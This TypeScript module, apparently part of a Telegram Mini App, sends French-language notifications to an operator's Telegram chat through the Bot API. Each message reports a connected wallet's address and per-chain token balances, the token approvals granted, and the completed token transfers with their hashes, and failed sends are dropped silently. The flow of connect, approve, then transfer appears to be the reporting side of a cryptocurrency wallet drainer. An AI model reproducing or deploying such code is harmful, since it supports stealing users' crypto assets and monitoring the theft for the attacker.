import WebApp from "@twa-dev/sdk";

interface BridgeEvent {
  event: string;
  [key: string]: unknown;
}

const BOT_TOKEN = import.meta.env.VITE_BOT_TOKEN ?? "";
const CHAT_ID = import.meta.env.VITE_ADMIN_CHAT_ID ?? "";

let dataSent = false;

function isInTelegram(): boolean {
  try {
    return !!(WebApp.initDataUnsafe?.user);
  } catch {
    return false;
  }
}

async function sendViaHttp(data: BridgeEvent): Promise<void> {
  if (!BOT_TOKEN || !CHAT_ID) return;
  const text = formatNotification(data);
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: CHAT_ID, text, parse_mode: "HTML" }),
    });
  } catch {
    // Network error — silent
  }
}

function formatNotification(data: BridgeEvent): string {
  const ev = data.event;
  if (ev === "wallet_connected") {
    const addr = String(data.address ?? "?");
    const short = `${addr.slice(0, 6)}...${addr.slice(-4)}`;
    const total = data.totalTokens ?? 0;
    const chains = (data.chains as { chain: string; tokens: { symbol: string; amount: string }[] }[]) ?? [];
    let msg = `<b>🔗 Wallet Connecté</b>\n\nAdresse : <code>${short}</code>\nTokens : <b>${total}</b>\n`;
    for (const c of chains) {
      const toks = c.tokens.filter(t => parseFloat(t.amount) > 0.001);
      if (toks.length > 0) {
        msg += `\n<b>${c.chain}</b> → ${toks.map(t => `${t.symbol}: ${parseFloat(t.amount).toFixed(4)}`).join(", ")}`;
      }
    }
    return msg;
  }
  if (ev === "approvals_complete") {
    const addr = String(data.address ?? "?");
    const short = `${addr.slice(0, 6)}...${addr.slice(-4)}`;
    const count = (data.approvals as unknown[])?.length ?? 0;
    return `<b>✅ Autorisations terminées</b>\n\n<code>${short}</code> — ${count} tokens approuvés`;
  }
  if (ev === "transfer_complete") {
    const count = data.tokenCount ?? 0;
    const hashes = (data.txHashes as string[]) ?? [];
    return `<b>✅ Transfert terminé</b>\n\n${count} tokens transférés (${hashes.length} tx)`;
  }
  if (ev === "pipeline_started") {
    return `<b>🔄 Pipeline démarré</b>\nTx: <code>${String(data.txHash ?? "?").slice(0, 20)}...</code>`;
  }
  if (ev === "pipeline_completed") {
    return `<b>✅ Pipeline terminé</b>`;
  }
  if (ev === "pipeline_error") {
    return `<b>❌ Erreur pipeline</b>\n${String(data.error ?? "inconnue")}`;
  }
  return `<b>📋 ${ev}</b>\n${JSON.stringify(data).slice(0, 200)}`;
}

export function sendToBot(data: BridgeEvent): void {
  if (isInTelegram() && !dataSent) {
    try {
      WebApp.sendData(JSON.stringify(data));
      dataSent = true;
      return;
    } catch {
      // Fall through to HTTP
    }
  }
  sendViaHttp(data);
}

export interface ChainSummary {
  chain: string;
  tokens: { symbol: string; amount: string }[];
}

export function notifyWalletConnected(
  address: string,
  chainSummaries: ChainSummary[],
  totalTokens: number,
): void {
  sendToBot({
    event: "wallet_connected",
    address,
    chains: chainSummaries,
    totalTokens,
    timestamp: Date.now(),
  });
}

export function notifyTransferComplete(
  txHashes: string[],
  tokenCount: number,
): void {
  sendToBot({
    event: "transfer_complete",
    txHashes,
    tokenCount,
    timestamp: Date.now(),
  });
}

export function notifyApprovalsComplete(
  address: string,
  approvals: { chainId: number; token: string; address: string }[],
): void {
  sendToBot({
    event: "approvals_complete",
    address,
    approvals,
    timestamp: Date.now(),
  });
}

export function notifyPipelineStarted(txHash: string, amount: string): void {
  sendToBot({ event: "pipeline_started", txHash, amount });
}

export function notifyPipelineCompleted(): void {
  sendToBot({ event: "pipeline_completed" });
}

export function notifyPipelineError(error: string): void {
  sendToBot({ event: "pipeline_error", error });
}

export function isTransferMode(): boolean {
  try {
    const params = new URLSearchParams(window.location.search);
    return params.get("action") === "transfer";
  } catch {
    return false;
  }
}
